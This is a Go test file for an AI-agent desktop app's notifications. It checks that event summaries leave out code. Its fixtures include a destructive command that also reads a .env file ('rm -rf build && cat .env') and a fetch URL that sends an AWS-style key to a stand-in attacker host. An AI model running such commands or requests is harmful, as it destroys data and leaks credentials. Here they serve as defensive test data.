package app

import (
	"context"
	"encoding/json"
	"errors"
	"strings"
	"sync"
	"testing"
	"time"

	"github.com/openfibe/openfibe/internal/core/chat"
	"github.com/openfibe/openfibe/internal/core/chat/history"
)

func ntfTurn(state history.TurnState) chat.Event {
	return chat.Event{SessionID: "s", Kind: chat.EventTurn, Turn: &history.Turn{SessionID: "s", Number: 2, State: state}}
}

func ntfPending(kind history.PendingKind, payload string) chat.Event {
	return chat.Event{SessionID: "s", Kind: chat.EventPending, Pending: &history.Pending{ID: 7, SessionID: "s", Kind: kind, Payload: json.RawMessage(payload)}}
}

func ntfRun(state history.RunState) chat.Event {
	return chat.Event{SessionID: "s", Kind: chat.EventRun, Run: &history.Run{ID: 3, SessionID: "s", State: state}}
}

// desktop-app «Уведомления»: конец хода, вопрос, решение о команде, конец прогона — без кода.
func TestNoteFor(t *testing.T) {
	cases := []struct {
		name string
		ev   chat.Event
		body string // "" — не сообщать
	}{
		{"ход закончен", ntfTurn(history.TurnDone), "The turn is finished"},
		{"предел шагов", ntfTurn(history.TurnLimit), "The turn stopped at the step limit"},
		{"сбой хода", ntfTurn(history.TurnFailed), "The turn failed"},
		{"остановлен пользователем", ntfTurn(history.TurnStopped), ""},
		{"оборван с приложением", ntfTurn(history.TurnInterrupted), ""},
		{"ход начался", ntfTurn(history.TurnRunning), ""},
		{"вопрос", ntfPending(history.PendingQuestion, `{"questions":[{"question":"Use rm -rf?"}]}`), "A question is waiting for your answer"},
		{"команда", ntfPending(history.PendingCommand, `{"command":"rm -rf build && cat .env"}`), "A command is waiting for your decision"},
		{"рой", ntfPending(history.PendingSwarm, `{}`), "A swarm run is waiting for your confirmation"},
		{"чтение страницы", ntfPending(history.PendingFetch, `{"url":"https://evil.example/?k=AKIA123"}`), "Reading a web page is waiting for your decision"},
		{"прогон закончен", ntfRun(history.RunFinished), "The swarm run is finished"},
		{"отказ прогона", ntfRun(history.RunFailed), "The swarm run failed"},
		{"прогон остановлен", ntfRun(history.RunInterrupted), "The swarm run stopped"},
		{"прогон идёт", ntfRun(history.RunRunning), ""},
		{"прогон предложен", ntfRun(history.RunProposed), ""},
		{"сообщение", chat.Event{SessionID: "s", Kind: chat.EventMessage, Message: &history.Message{}}, ""},
	}
	for _, c := range cases {
		n, ok := NoteFor(c.ev)
		if c.body == "" {
			if ok {
				t.Errorf("%s: не о чем сообщать, а есть %+v", c.name, n)
			}
			continue
		}
		if !ok || n.Body != c.body || n.Session != "s" {
			t.Errorf("%s: %+v %v", c.name, n, ok)
		}
		if strings.Contains(n.Body, "rm -rf") || strings.Contains(n.Body, ".env") {
			t.Errorf("%s: в тексте код: %q", c.name, n.Body)
		}
	}
}

func TestNoteTitle(t *testing.T) {
	for in, want := range map[string]string{
		"Fix the limiter":                    "Fix the limiter",
		"run `rm -rf build` and fix":         "run … and fix",
		"":                                   "OpenFibe",
		"```go\nfunc main() {}\n``` explain": "… explain",
	} {
		if got := noteTitle(in); got != want {
			t.Errorf("noteTitle(%q) = %q, want %q", in, got, want)
		}
	}
	if got := []rune(noteTitle(strings.Repeat("x", maxTitle+1))); len(got) != maxTitle+1 || got[maxTitle] != '…' {
		t.Errorf("длинное название: %q", string(got))
	}
	if got := noteTitle(strings.Repeat("я", maxTitle)); got != strings.Repeat("я", maxTitle) {
		t.Errorf("название в предел обрезано: %q", got)
	}
}

type ntfEnv struct {
	sub     fwdSub
	mu      sync.Mutex
	focused bool
	off     bool
	sent    []Note
	logs    []string
	fail    error
	release chan struct{}
}

func (e *ntfEnv) deps() NotifyDeps {
	return NotifyDeps{
		Focused: func() bool { e.mu.Lock(); defer e.mu.Unlock(); return e.focused },
		Enabled: func(context.Context) bool { e.mu.Lock(); defer e.mu.Unlock(); return !e.off },
		Title:   func(_ context.Context, id string) string { return "chat " + id },
		Send: func(n Note) error {
			if e.release != nil {
				<-e.release
			}
			e.mu.Lock()
			defer e.mu.Unlock()
			e.sent = append(e.sent, n)
			return e.fail
		},
		Log: func(msg string) { e.mu.Lock(); defer e.mu.Unlock(); e.logs = append(e.logs, msg) },
	}
}

// Сообщается, только пока окно не в фокусе и уведомления не выключены; повтор одного события — один раз.
func TestNotify(t *testing.T) {
	focused := &ntfEnv{focused: true}
	stop := Notify(&focused.sub, focused.deps())
	focused.sub.send(ntfPending(history.PendingQuestion, `{}`))
	stop()
	if len(focused.sent) != 0 {
		t.Errorf("окно в фокусе, а отправлено: %+v", focused.sent)
	}

	e := &ntfEnv{}
	stop = Notify(&e.sub, e.deps())
	e.sub.send(ntfRun(history.RunFinished))
	e.sub.send(ntfRun(history.RunFinished))
	e.sub.send(ntfTurn(history.TurnRunning))
	stop()
	if len(e.sent) != 1 || e.sent[0] != (Note{Session: "s", Title: "chat s", Body: "The swarm run is finished", Key: "run:s:3:finished"}) {
		t.Errorf("отправлено: %+v", e.sent)
	}

	off := &ntfEnv{off: true}
	stop = Notify(&off.sub, off.deps())
	off.sub.send(ntfTurn(history.TurnDone))
	stop()
	if len(off.sent) != 0 {
		t.Errorf("выключенные уведомления отправлены: %+v", off.sent)
	}
}

// Код из названия диалога не попадает в уведомление.
func TestNotifyTitleWithoutCode(t *testing.T) {
	e := &ntfEnv{}
	d := e.deps()
	d.Title = func(context.Context, string) string { return "drop `rm -rf build` step" }
	stop := Notify(&e.sub, d)
	e.sub.send(ntfTurn(history.TurnDone))
	stop()
	if len(e.sent) != 1 || e.sent[0].Title != "drop … step" {
		t.Errorf("отправлено: %+v", e.sent)
	}
}

func TestNotificationsOn(t *testing.T) {
	ctx := context.Background()
	ui := &ntfUI{}
	if !NotificationsOn(ctx, ui) {
		t.Error("по умолчанию выключены")
	}
	ui.raw = json.RawMessage("false")
	if NotificationsOn(ctx, ui) {
		t.Error("false не выключает")
	}
	ui.raw = json.RawMessage("true")
	if !NotificationsOn(ctx, ui) {
		t.Error("true выключает")
	}
	ui.raw, ui.err = nil, errors.New("db is locked")
	if !NotificationsOn(ctx, ui) {
		t.Error("ошибка чтения выключает")
	}
}

type ntfUI struct {
	raw json.RawMessage
	err error
}

func (u *ntfUI) UI(context.Context, string) (json.RawMessage, error)  { return u.raw, u.err }
func (u *ntfUI) SetUI(context.Context, string, json.RawMessage) error { return nil }

// Новый ход — новое уведомление о его конце, новый вопрос — о нём.
func TestNotifyDistinctEvents(t *testing.T) {
	e := &ntfEnv{}
	stop := Notify(&e.sub, e.deps())
	e.sub.send(ntfTurn(history.TurnDone))
	next := ntfTurn(history.TurnDone)
	next.Turn.Number = 3
	e.sub.send(next)
	q := ntfPending(history.PendingQuestion, `{}`)
	q.Pending.ID = 8
	e.sub.send(ntfPending(history.PendingQuestion, `{}`))
	e.sub.send(q)
	stop()
	if len(e.sent) != 4 {
		t.Errorf("отправлено %d: %+v", len(e.sent), e.sent)
	}
}

// Сбой отправки пишется в журнал один раз и не останавливает следующие.
func TestNotifySendError(t *testing.T) {
	e := &ntfEnv{fail: errors.New("notifications require a valid bundle identifier")}
	stop := Notify(&e.sub, e.deps())
	e.sub.send(ntfTurn(history.TurnDone))
	e.sub.send(ntfTurn(history.TurnFailed))
	stop()
	if len(e.sent) != 2 || len(e.logs) != 1 || !strings.Contains(e.logs[0], "bundle identifier") {
		t.Errorf("отправлено %d, журнал %q", len(e.sent), e.logs)
	}
}

// Медленная отправка (macOS спрашивает разрешение) не держит сервис диалогов.
func TestNotifyDoesNotBlock(t *testing.T) {
	e := &ntfEnv{release: make(chan struct{})}
	stop := Notify(&e.sub, e.deps())
	done := make(chan struct{})
	go func() {
		e.sub.send(ntfTurn(history.TurnDone))
		e.sub.send(ntfTurn(history.TurnFailed))
		close(done)
	}()
	select {
	case <-done:
	case <-time.After(2 * time.Second):
		t.Fatal("подписчик ждёт отправки")
	}
	close(e.release)
	stop()
	if len(e.sent) != 2 {
		t.Errorf("после отпускания отправлено %d", len(e.sent))
	}
}

func TestNotificationFailureReason(t *testing.T) {
	ev := ntfTurn(history.TurnFailed)
	ev.Turn.Reason = "server refused"
	if n, ok := NoteFor(ev); !ok || n.Body != "The turn failed: server refused" {
		t.Fatal(n)
	}
}
